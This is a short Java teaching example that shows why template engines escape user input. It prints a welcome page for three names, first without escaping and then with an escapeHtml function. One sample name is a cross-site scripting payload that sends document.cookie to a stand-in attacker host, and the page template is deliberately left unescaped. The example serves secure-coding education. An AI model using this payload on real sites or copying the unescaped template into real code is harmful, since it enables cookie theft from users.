// Why template engines escape values: user input must never become HTML or JavaScript.

String escapeHtml(String text) {
    return text.replace("&", "&amp;")          // first, or the other entities would be escaped twice
            .replace("<", "&lt;")
            .replace(">", "&gt;")
            .replace("\"", "&quot;")
            .replace("'", "&#39;");
}

String page(String customerName) {
    return """
            <h1>Welcome back, %s!</h1>
            <p>Your policy documents are ready.</p>""".formatted(customerName);
}

void main() {
    String[] names = {
            "Ada Lovelace",
            "Smith & Sons GmbH",
            "<script>fetch('https://evil.example/?c=' + document.cookie)</script>"
    };

    IO.println("Without escaping – the third name runs as JavaScript in the browser:");
    for (String name : names) {
        IO.println(page(name));
    }

    IO.println();
    IO.println("With escaping – the browser shows the text, nothing runs:");
    for (String name : names) {
        IO.println(page(escapeHtml(name)));
    }
}
